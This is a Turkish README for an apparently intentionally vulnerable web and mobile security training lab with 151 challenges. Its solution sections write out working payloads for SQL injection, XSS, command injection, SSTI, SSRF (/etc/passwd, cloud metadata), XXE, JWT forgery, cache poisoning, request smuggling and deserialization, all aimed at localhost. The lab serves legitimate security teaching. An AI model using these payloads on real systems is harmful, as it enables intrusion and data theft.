# ZaafHUB — 151 zafiyetli web + mobil laboratuvarı

ZaafHUB, Northstar Supply adlı küçük bir mağazanın vitrini gibi görünen; arka planda ise Juice Shop tarzı puanlı, ipuçlu ve otomatik doğrulanan bir güvenlik eğitim laboratuvarı. Amaç tek bir "flag" bulmak değil; SQL enjeksiyonundan request smuggling'e, IDOR'dan mobil WebView XSS'ine kadar **14 kategoride 151 zafiyeti** gerçek endpoint'ler üzerinde sömürmek.

![ZaafHUB dashboard](writeup/01-dashboard.png)

> Bu laboratuvar bilinçli olarak güvensizdir. Yalnızca yerel makinede veya izole bir ağda çalıştırın. Üretim ortamına taşımayın.

## İçindekiler

- [Ne var?](#ne-var)
- [Mimari](#mimari)
- [Çalıştırma](#çalıştırma)
- [Puanlama ve flag sistemi](#puanlama-ve-flag-sistemi)
- [Kategori dağılımı](#kategori-dağılımı)
- [Adım adım çözümler](#adım-adım-çözümler)
- [Mobil taraf](#mobil-taraf)
- [Doğrulama ve testler](#doğrulama-ve-testler)
- [Tam liste](#tam-liste)

## Ne var?

- **Web konsolu:** Dashboard, challenge board, canlı skor tablosu, API playground, mağaza ve DOM XSS arama sayfası.
- **Mobil istemci:** Expo tabanlı iOS/Android uygulaması. Aynı API'yi kullanır; hardcoded secret, insecure storage, exported activity, BOLA ve WebView XSS gibi mobil odaklı görevleri vardır.
- **151 challenge:** 39 Easy, 46 Medium, 48 Hard, 18 Expert. Toplam **4.880 puan**.
- **Otomatik doğrulama:** Çoğu challenge, zafiyet tetiklendiği anda çözülür. Alternatif olarak `ZAF{CHALLENGE-ID}` formatındaki flag gönderilebilir.
- **Gerçek veri:** Ürünler, siparişler, kullanıcılar, yorumlar, faturalar ve loglar API üzerinden sunulur.
- **Tekrar üretilebilir test:** `npm test` içindeki test, 151 challenge'ın tamamını gerçek HTTP istekleriyle sömürür ve skoru doğrular.

![Challenge board](writeup/02-challenges.png)

## Mimari

| Parça                           | Teknoloji                           | Görev                                                                 |
| ------------------------------- | ----------------------------------- | --------------------------------------------------------------------- |
| `apps/api`                      | Node.js + Express 5 + `node:sqlite` | Zafiyetli endpoint'ler, challenge motoru, puanlama, static sızıntılar |
| `apps/web`                      | React 19 + Vite                     | Dashboard, challenge board, playground, mağaza, DOM XSS               |
| `apps/mobile`                   | Expo / React Native                 | Mobil laboratuvar istemcisi                                           |
| `packages/shared`               | TypeScript                          | Ortak model tanımları                                                 |
| `scripts/verify-challenges.mjs` | Node                                | 151 challenge için uçtan uca exploit koşucusu                         |

Motorda her challenge şu alanlarla tanımlı: `id`, `title`, `category`, `difficulty`, `points`, `description`, `hint`, `flag`. Oyuncu kimliği `x-player` header'ı veya `zh_player` cookie'siyle taşınır; ilerleme `.data/lab-progress.json` içinde saklanır.

## Çalıştırma

```sh
npm ci
npm run build
npm start
```

Açılan adres: <http://127.0.0.1:8790>. Geliştirme için:

```sh
npm run dev        # API :8790 + Vite :5175
```

Mobil istemci:

```sh
npm run mobile:ios
# veya
npm run mobile:android
```

Web konsolunda **Mobile → Generate pairing code** ile kod alın, Expo uygulamasına girin.

## Puanlama ve flag sistemi

- Her challenge'ın flag'i `ZAF{CHALLENGE-ID}` biçimindedir. Örneğin: `ZAF{DEFAULT-CREDENTIALS}`.
- Challenge board'daki karta flag girip **Submit** diyebilirsiniz.
- Daha eğlencelisi: zafiyeti doğrudan tetikleyin. Endpoint, sömürüyü fark ettiğinde challenge'ı otomatik çözer ve yanıta `X-Challenge-Solved` header'ı ekler.
- API ile oynamak için aynı oyuncu kimliğini kullanın:

```sh
curl -H 'x-player: hunter' http://127.0.0.1:8790/api/lab/progress
curl -H 'x-player: hunter' http://127.0.0.1:8790/api/lab/catalog
```

![Çözülen challenge](writeup/03-challenge-solved.png)

## Kategori dağılımı

| Kategori                   | Adet | Örnek zafiyetler                                                        |
| -------------------------- | ---: | ----------------------------------------------------------------------- |
| SQL & NoSQL Injection      |   13 | login bypass, UNION, blind, time-based, stacked, NoSQL `$ne`, LDAP      |
| Cross-Site Scripting       |   13 | reflected, stored, DOM, SVG, JSONP, CSP bypass, cookie theft            |
| Command Injection & SSTI   |    9 | ping, DNS, backup, blind callback, `{{7*7}}`, process.env               |
| Authentication & Session   |   17 | default creds, JWT none/weak/kid, reset token, 2FA, OAuth state         |
| Access Control (IDOR/BOLA) |   11 | order/invoice/profile IDOR, mobile BOLA, mass assignment, tenant header |
| Business Logic             |   11 | price tampering, negative quantity, coupon stacking, race, refund abuse |
| Files & Paths              |   11 | path traversal, LFI/RFI, zip slip, upload, .git, backup, source map     |
| SSRF & Network             |    9 | localhost, file://, metadata, gopher, redirect, blind SSRF, XXE         |
| API & GraphQL              |   11 | introspection, GraphQL IDOR/injection, batching, API version bypass     |
| Cache & HTTP               |   12 | cache poisoning/deception, CL.TE, TE.CL, desync, open redirect, CORS    |
| Cryptography               |    7 | MD5, ECB, predictable OTP/PRNG, base64, hardcoded key, XOR              |
| Deserialization            |    6 | prototype pollution, node-serialize, YAML, PHP, Java, JSON proto        |
| Mobile                     |    9 | hardcoded secret, storage, logs, backup, exported activity, WebView     |
| Information Disclosure     |   12 | .env, robots, .git, logs, stack trace, actuator, package.json           |

Tam liste ve ipuçları: [`docs/CHALLENGES.md`](CHALLENGES.md).

## Adım adım çözümler

Aşağıdaki örnekler gerçek uygulamaya karşı çalışır. Her biri `npm test` sırasında da otomatik doğrulanır.

### 1. SQL injection ile admin girişi

Login endpoint'i sorguyu string birleştirmeyle kurar:

```http
POST /api/lab/auth/login
Content-Type: application/json

{"username":"' OR 1=1--","password":"x"}
```

Yanıt, `role: "admin"` olan kullanıcıyı döner. `sqli-login-bypass` otomatik çözülür.

Katalog aramasında ise `UNION` ile gizli satır çekilir:

```sh
curl 'http://127.0.0.1:8790/api/lab/products?search=%27%20UNION%20SELECT%201--'
```

Yanıtta `ZH-SQLI-UNION` adlı sahte ürün ve flag görünür.

### 2. Reflected, stored ve DOM XSS

```sh
# Reflected
curl 'http://127.0.0.1:8790/api/lab/xss/reflect?name=%3Cscript%3Ealert(1)%3C/script%3E'

# Stored review
curl -X POST http://127.0.0.1:8790/api/lab/xss/reviews \
  -H 'content-type: application/json' \
  -d '{"body":"<img src=x onerror=alert(1)>","format":"html"}'
```

Web arayüzünde **Search** sayfası, `q` parametresini `innerHTML` içine yazar. Şu payload DOM XSS'i tetikler:

```html
<img src="x" onerror="alert(document.domain)" />
```

![DOM XSS](writeup/06-dom-xss.png)

Sayfadaki **Send DOM-XSS beacon** butonu, script çalıştığında gönderilen beacon'ı simüle eder ve görevi çözer.

### 3. Command injection

Ping aracı host'u doğrudan shell'e verir:

```sh
curl 'http://127.0.0.1:8790/api/lab/ping?host=127.0.0.1%3B%20id'
```

Çıktıda `uid=...` görünür. Playground'daki **Ping tool** kartı bunu görselleştirir.

![Command injection](writeup/04-playground-cmdi.png)

Blind varyantta çıktı yoktur; callback kullanın:

```sh
curl 'http://127.0.0.1:8790/api/lab/ping/blind?host=127.0.0.1%3B%20curl%20http://127.0.0.1:8790/api/lab/hit/cmdi'
```

### 4. SSTI

```sh
curl 'http://127.0.0.1:8790/api/lab/ssti?name=%7B%7B7*7%7D%7D'
```

`Hello 49!` döner. Daha ileri seviye:

```sh
curl 'http://127.0.0.1:8790/api/lab/ssti/rce?name=process.env.ZH_SSTI_FLAG'
```

### 5. IDOR / BOLA

Sipariş, fatura ve profil kimlikleri sıralıdır ve sahiplik kontrolü yoktur:

```sh
curl http://127.0.0.1:8790/api/lab/orders/1002      # alice'in siparişi
curl http://127.0.0.1:8790/api/lab/invoices/1002    # alice'in faturası
curl http://127.0.0.1:8790/api/lab/users/3          # alice'in profili
curl http://127.0.0.1:8790/api/lab/mobile/orders/1003
```

Mobil API'de aynı hata `mobile-bola` olarak ayrı puanlanır.

### 6. JWT saldırıları

`/api/lab/jwt/profile` üç ayrı hatayı kabul eder:

```js
// alg=none
header = { alg: 'none', typ: 'JWT' };
payload = { sub: 1, role: 'admin' };
token = base64url(header) + '.' + base64url(payload) + '.';
```

```js
// zayıf secret: zaafhub
// kid path traversal: kid=/dev/null, boş secret ile imzala
```

Üçü de ayrı challenge: `jwt-none`, `jwt-weak-secret`, `jwt-kid-traversal`.

### 7. SSRF ve XXE

```sh
curl 'http://127.0.0.1:8790/api/lab/fetch?url=file:///etc/passwd'
curl 'http://127.0.0.1:8790/api/lab/fetch?url=http://169.254.169.254/latest/meta-data/'
curl 'http://127.0.0.1:8790/api/lab/fetch?url=gopher://127.0.0.1:6379/_INFO'
```

XXE:

```xml
<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]>
<x>&f;</x>
```

```sh
curl -X POST http://127.0.0.1:8790/api/lab/xml \
  -H 'content-type: application/xml' \
  --data-binary '<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>'
```

### 8. İş mantığı: fiyat, negatif adet ve race condition

```sh
curl -X POST http://127.0.0.1:8790/api/lab/shop/cart \
  -H 'content-type: application/json' \
  -d '{"id":2,"price":1}'

curl -X POST http://127.0.0.1:8790/api/lab/shop/checkout \
  -H 'content-type: application/json' \
  -d '{"total":1,"currency":"JPY"}'
```

Hediye kartı bakiyesi atomik güncellenmez. İki eşzamanlı istek bakiyeyi iki kez düşürür:

```sh
curl -X POST http://127.0.0.1:8790/api/lab/shop/gift-card -H 'content-type: application/json' -d '{"code":"GIFT-1001"}' &
curl -X POST http://127.0.0.1:8790/api/lab/shop/gift-card -H 'content-type: application/json' -d '{"code":"GIFT-1001"}' &
wait
```

### 9. Cache poisoning, deception ve request smuggling

Cache anahtarı `X-Forwarded-Host`'u yok sayar:

```sh
curl -H 'X-Forwarded-Host: evil.example' http://127.0.0.1:8790/api/lab/cache/page
curl http://127.0.0.1:8790/api/lab/cache/page        # zehirli yanıt
```

Cache deception, `account.css` yolunun kullanıcı verisiyle önbelleğe alınmasıdır:

```sh
curl http://127.0.0.1:8790/api/lab/cache/account.css
```

Smuggling laboratuvarı proxy'nin CL/TE kararlarını modeller. Endpoint hem `Content-Length` hem `Transfer-Encoding` gördüğünde ve `X-Smuggled` işareti taşıdığında CL.TE / TE.CL görevini çözer:

```http
POST /api/lab/smuggle HTTP/1.1
Host: 127.0.0.1:8790
Content-Length: 2
Transfer-Encoding: chunked
X-Smuggled: 1

{}
```

### 10. Deserialization

```sh
# Prototype pollution
curl -X POST http://127.0.0.1:8790/api/lab/deserialize/merge \
  -H 'content-type: application/json' \
  -d '{"__proto__":{"polluted":"yes"}}'

# node-serialize tarzı fonksiyon çağrısı
curl -X POST http://127.0.0.1:8790/api/lab/deserialize/node \
  -H 'content-type: application/json' \
  -d '{"rce":"_$$ND_FUNC$$_function(){return 7*7}()"}'
```

PHP ve Java payload'ları base64 olarak gönderilir; `O:` ve `rO0AB` sihirli baytları yeterlidir.

### 11. Bilgi sızıntısı

```sh
curl http://127.0.0.1:8790/.env
curl http://127.0.0.1:8790/robots.txt
curl http://127.0.0.1:8790/.git/HEAD
curl http://127.0.0.1:8790/backup.zip
curl http://127.0.0.1:8790/logs/app.log
curl http://127.0.0.1:8790/api/lab/debug
curl http://127.0.0.1:8790/api/lab/actuator/env
```

`/api/lab/boom` bilinçli olarak stack trace döndürür.

### 12. Mobil

Mobil uygulama aynı API'yi kullanır; ancak kendine ait hataları vardır:

```sh
curl http://127.0.0.1:8790/api/lab/mobile/config       # hardcoded API key
curl http://127.0.0.1:8790/api/lab/mobile/storage      # token in SharedPreferences
curl http://127.0.0.1:8790/api/lab/mobile/logs         # verbose OkHttp log
curl http://127.0.0.1:8790/api/lab/mobile/backup       # adb backup içeriği
curl http://127.0.0.1:8790/api/lab/mobile/exported     # exported DebugActivity
curl http://127.0.0.1:8790/api/lab/mobile/invoices/1003
```

WebView, gelen HTML'i `unsafe-inline` CSP ile yükler:

```sh
curl 'http://127.0.0.1:8790/api/lab/mobile/webview?html=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'
```

![Mobil dashboard](writeup/08-mobile-dashboard.png)

![Mobil challenge listesi](writeup/09-mobile-challenges.png)

![Mobil laboratuvar sayfası](writeup/10-mobile-labs.png)

## Doğrulama ve testler

### Challenge doğrulama

```sh
npm test
```

Bu komut şunları çalıştırır:

1. Mobil eşleştirme ve oturum testleri.
2. Sağlayıcı yönlendirme testleri.
3. **151 challenge doğrulama testi:** `scripts/verify-challenges.mjs` her challenge için gerçek HTTP isteği atar ve skorun `151/151` olduğunu doğrular.

Örnek çıktı:

```text
Solved 151/151 (151 checks)
Player: test-suite
```

Tek başına çalıştırmak için:

```sh
npm run build -w @zaafhub/api
ZAAFHUB_PORT=8790 npm start &          # ayrı terminalde
ZH_BASE=http://127.0.0.1:8790 node scripts/verify-challenges.mjs
```

### Tarayıcı testleri

```sh
npx playwright install chromium
npm run test:e2e
```

Kapsam: dashboard, challenge board, flag gönderimi, DOM XSS beacon, mağaza yorumu ve mobil görünüm.

### Ekran görüntülerini yenileme

```sh
npm run build
node scripts/capture-writeup.mjs        # docs/writeup/*.png
node scripts/generate-challenge-doc.mjs # docs/CHALLENGES.md
```

## Tam liste

151 görevin tamamı, zorluk seviyeleri ve ipuçları [`docs/CHALLENGES.md`](CHALLENGES.md) dosyasında. Bazı öne çıkanlar:

- `sqli-union-search`, `sqli-time-based`
- `xss-dom`, `xss-mxss`, `xss-cookie-theft`
- `jwt-kid-traversal`, `predictable-reset-token`
- `race-condition`, `coupon-stacking`
- `zip-slip`, `log-poisoning`
- `ssrf-gopher`, `xxe-ssrf`
- `cache-poisoning`, `cache-deception`, `request-smuggling-clte`, `request-smuggling-tecl`
- `prototype-pollution`, `yaml-deserialization`
- `mobile-pinning-bypass`, `mobile-webview-xss`

## Notlar ve sınırlar

- Request smuggling ve bazı proxy davranışları, tek süreçli laboratuvarı sadeleştirmek için header tabanlı simüle edilir; yine de gerçek CL/TE çelişkisini ve `X-Smuggled` işaretini kullanır.
- Dosya yükleme endpoint'i multipart yerine JSON (`name`, `content`) kabul eder; bu, tarayıcıdan ve testlerden tekrarlanabilir exploit yazmayı kolaylaştırır.
- Bazı zafiyetler kasıtlı olarak "gerçekçi ama küçük" tutulmuştur. Amaç her birini ayrı bir üretim kodu gibi değil, öğrenilebilir bir oracle olarak sunmaktır.
- Laboratuvarı internete açmayın: `/.env`, `/.git`, loglar ve zayıf sırlar herkese açıktır.

İyi avlar. 🕵️
